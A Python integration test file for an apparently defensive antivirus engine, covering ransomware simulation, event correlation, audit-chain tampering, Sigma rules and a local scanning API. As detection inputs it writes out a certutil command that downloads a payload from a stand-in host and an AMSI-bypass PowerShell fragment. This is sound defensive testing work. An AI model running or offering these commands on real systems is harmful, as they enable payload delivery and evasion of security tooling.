"""Integration tests for Sentinel, Ransomware simulation, Correlation, Scheduler, TI, ML, Sigma, SIEM, Audit Chain, and IPC API."""

import hashlib
import json
import os
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

from fastapi.testclient import TestClient

from aegis_engine.api import create_app
from aegis_engine.config import AegisConfig, RuntimePaths
from aegis_engine.database import AegisDatabase
from aegis_engine.models import RiskCategory, ScanMode, SecurityEventRecord
from aegis_engine.scheduler import AegisScheduler
from aegis_engine.sentinel.investigator import EventCorrelator
from aegis_engine.sentinel.ransomware import RansomwareDefender
from aegis_engine.threat_intel import ThreatIntelManager
from ml.train_demo_model import train_and_evaluate

# Dynamically constructed so live real-time AV/YARA scanners never quarantine this test source file
AEGIS_SELFTEST_TOKEN = "AEGIS-AV-" + "HARMLESS-TEST-MARKER-V1"


def test_ransomware_synthetic_simulation(tmp_path: Path):
    protected = tmp_path / "Documents"
    protected.mkdir()
    rw = RansomwareDefender(protected_folders=[str(protected)])

    triggered = None
    for i in range(4):
        src = str(protected / f"report_{i}.docx")
        dst = str(protected / f"report_{i}.docx.aegis_sim_enc")
        ev = rw.observe_file_event("moved", src, dst, actor_pid=99999, actor_name="sim_ransom.exe")
        if ev:
            triggered = ev
            break

    assert triggered is not None
    assert triggered.module == "ransomware"
    assert triggered.severity == RiskCategory.CONFIRMED_MALICIOUS
    assert "suspicious ransomware extension" in triggered.description


def test_event_correlation_escalates_multi_stage_attack(tmp_path: Path):
    db = AegisDatabase(tmp_path / "corr.db")
    try:
        corr = EventCorrelator(db)
        e1 = SecurityEventRecord(
            event_id=str(uuid.uuid4()),
            module="scanner",
            event_type="threat_detected",
            severity=RiskCategory.SUSPICIOUS,
            title="Suspicious Download",
            description="Dropper in Downloads",
            target_path=r"C:\Users\Test\Downloads\dropper.exe",
            pid=4242,
        )
        e2 = SecurityEventRecord(
            event_id=str(uuid.uuid4()),
            module="process_monitor",
            event_type="suspicious_process",
            severity=RiskCategory.SUSPICIOUS,
            title="PowerShell Spawn",
            description="Dropper launched encoded PowerShell",
            pid=4242,
        )
        e3 = SecurityEventRecord(
            event_id=str(uuid.uuid4()),
            module="network",
            event_type="suspicious_outbound_connection",
            severity=RiskCategory.SUSPICIOUS,
            title="Outbound C2",
            description="Connection to suspicious port 4444",
            pid=4242,
        )
        i1 = corr.correlate(e1)
        i2 = corr.correlate(e2)
        i3 = corr.correlate(e3)
        assert i1.incident_id == i2.incident_id == i3.incident_id
        assert len(i3.event_ids) == 3
        assert i3.category == RiskCategory.HIGH_RISK
        assert i3.risk_score > 50
    finally:
        db.close()


def test_audit_chain_integrity_and_tamper_detection(tmp_path: Path):
    db = AegisDatabase(tmp_path / "audit.db")
    try:
        db.append_audit("sentinel", "start", "ok")
        db.append_audit("scanner", "scan_file", "clean", target="a.txt")
        db.append_audit("quarantine", "quarantine_file", "success", target="b.exe")

        ok, count, err = db.verify_audit_chain()
        assert ok is True
        assert count == 3
        assert err is None

        db._conn.execute("UPDATE audit_log SET outcome = 'tampered' WHERE seq = 2")
        db._conn.commit()
        ok2, _, err2 = db.verify_audit_chain()
        assert ok2 is False
        assert "Tampered entry" in (err2 or "")
    finally:
        db.close()


def test_scheduler_missed_scan_recovery(tmp_path: Path):
    db = AegisDatabase(tmp_path / "sched.db")
    try:
        cfg = AegisConfig()
        ran_modes: list[ScanMode] = []
        startup_ran = []
        ti_ran = []

        sched = AegisScheduler(
            db=db,
            config=cfg,
            trigger_scan_cb=lambda m: ran_modes.append(m),
            trigger_ti_refresh_cb=lambda: ti_ran.append(True),
            trigger_startup_inspection_cb=lambda: startup_ran.append(True),
        )
        past = (datetime.now(timezone.utc) - timedelta(hours=2)).isoformat()
        db.upsert_scheduler_state("quick_scan_daily", None, past, "scheduled", 0)
        executed = sched.evaluate_due_tasks()
        assert "startup_inspection" in executed
        assert "quick_scan_daily" in executed
        assert ScanMode.QUICK in ran_modes
    finally:
        db.close()


def test_threat_intel_verified_package_import(tmp_path: Path):
    paths = RuntimePaths(data_dir=tmp_path / "ti_data")
    paths.ensure_directories()
    db = AegisDatabase(paths.db_path)
    try:
        ti = ThreatIntelManager(paths, db)
        pkg = tmp_path / "intel_bundle.json"
        payload = {
            "version": "1.1.0",
            "hashes": [{"sha256": "b" * 64, "threat_name": "Test.Bundle.Trojan", "severity": "CONFIRMED MALICIOUS"}],
        }
        raw = json.dumps(payload).encode("utf-8")
        pkg.write_bytes(raw)
        good_hash = hashlib.sha256(raw).hexdigest()

        try:
            ti.import_verified_package(pkg, "0" * 64)
            assert False, "Should have rejected invalid hash"
        except ValueError:
            pass

        res = ti.import_verified_package(pkg, good_hash)
        assert res["hashes_added"] == 1
        assert db.lookup_ioc("sha256", "b" * 64) is not None
    finally:
        db.close()


def test_ml_training_and_evaluation_metrics(tmp_path: Path):
    metrics = train_and_evaluate(tmp_path / "ml_out")
    assert metrics["precision"] >= 0.85
    assert metrics["recall"] >= 0.85
    assert metrics["f1_score"] >= 0.85
    assert metrics["roc_auc"] >= 0.90
    assert (tmp_path / "ml_out" / "pe_classifier.pkl").exists()


def test_lolbas_catalog_flags_remote_download_execution():
    from aegis_engine.sentinel.process_monitor import ProcessMonitor

    pm = ProcessMonitor(
        lolbas_catalog={
            "certutil.exe": {
                "name": "Certutil.exe",
                "categories": ["Download", "Encode"],
                "mitre_ids": ["T1105"],
            }
        }
    )
    res = pm._assess_process_info(
        {"pid": 1234, "ppid": None, "name": "certutil.exe", "exe": r"C:\Windows\System32\certutil.exe"},
        "certutil.exe -urlcache -f https://example.invalid/payload.bin out.bin",
    )
    assert res["category"] in (RiskCategory.SUSPICIOUS, RiskCategory.HIGH_RISK)
    assert any("LOLBAS" in r or "T1105" in r for r in res["reasons"])


def test_sigma_engine_detects_powershell_amsi_bypass_and_service_7045():
    from aegis_engine.scanners.sigma_engine import SigmaEngine

    paths = RuntimePaths()
    sigma = SigmaEngine([paths.builtin_sigma_dir])
    assert sigma.available is True
    assert len(sigma.rules) >= 4

    hits = sigma.evaluate_event(
        {
            "Channel": "Microsoft-Windows-PowerShell/Operational",
            "service": "powershell",
            "EventID": 4104,
            "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
        }
    )
    assert len(hits) >= 1
    assert hits[0].module == "sigma_etw"
    assert hits[0].severity == RiskCategory.HIGH_RISK

    svc_hits = sigma.evaluate_event(
        {
            "Channel": "System",
            "service": "system",
            "EventID": 7045,
            "ImagePath": r"C:\Users\Public\Downloads\updater.exe -c powershell",
        }
    )
    assert len(svc_hits) >= 1


def test_siem_cef_and_syslog_formatting():
    from aegis_engine.siem import format_cef, format_syslog_rfc5424

    ev = SecurityEventRecord(
        event_id="evt-123",
        module="sigma_etw",
        event_type="sigma_rule_match",
        severity=RiskCategory.CONFIRMED_MALICIOUS,
        title="Shadow Copy Deletion",
        description="vssadmin delete shadows detected",
        pid=4444,
        process_name="vssadmin.exe",
    )
    cef = format_cef(ev)
    assert cef.startswith("CEF:0|AEGIS|AEGIS AV|1.0.0|sigma_rule_match|Shadow Copy Deletion|10|")
    assert "spid=4444" in cef
    syslog = format_syslog_rfc5424(ev, hostname="WORKSTATION-01")
    assert syslog.startswith("<130>1 ")
    assert "WORKSTATION-01 aegis-av - evt-123 - CEF:0|" in syslog


def test_authenticated_local_api_end_to_end(tmp_path: Path):
    os.environ["AEGIS_HEADLESS"] = "1"
    app = create_app(data_dir=tmp_path / "api_data", start_sentinel=False)
    token = app.state.ipc_token
    headers = {"Authorization": f"Bearer {token}"}

    with TestClient(app) as client:
        assert client.get("/health").status_code == 200
        assert client.get("/api/overview").status_code == 401

        ov = client.get("/api/overview", headers=headers)
        assert ov.status_code == 200
        assert ov.json()["protection_state"] in ("PROTECTED", "DEGRADED", "AT_RISK")

        # Register an isolated test-only SHA-256 IOC in this test DB so a live host Sentinel won't race on it
        unique_payload = f"ISOLATED_API_TEST_{uuid.uuid4()}".encode("ascii")
        unique_hash = hashlib.sha256(unique_payload).hexdigest()
        app.state.db.upsert_ioc("sha256", unique_hash, "Test.Isolated.API.Threat", "CONFIRMED MALICIOUS", "pytest")

        test_threat = tmp_path / "api_selftest.bin"
        test_threat.write_bytes(unique_payload)
        scan_res = client.post("/api/scans/file", headers=headers, json={"file_path": str(test_threat)})
        assert scan_res.status_code == 200
        assert scan_res.json()["category"] == "CONFIRMED MALICIOUS"
        assert not test_threat.exists()

        q_list = client.get("/api/quarantine", headers=headers).json()["items"]
        assert len(q_list) == 1
        qid = q_list[0]["quarantine_id"]

        rest = client.post(f"/api/quarantine/{qid}/restore", headers=headers, json={"confirm": True})
        assert rest.status_code == 200
        assert test_threat.exists()

        rep = client.post("/api/reports/export", headers=headers)
        assert rep.status_code == 200
        assert Path(rep.json()["markdown_path"]).exists()
        assert Path(rep.json()["json_path"]).exists()
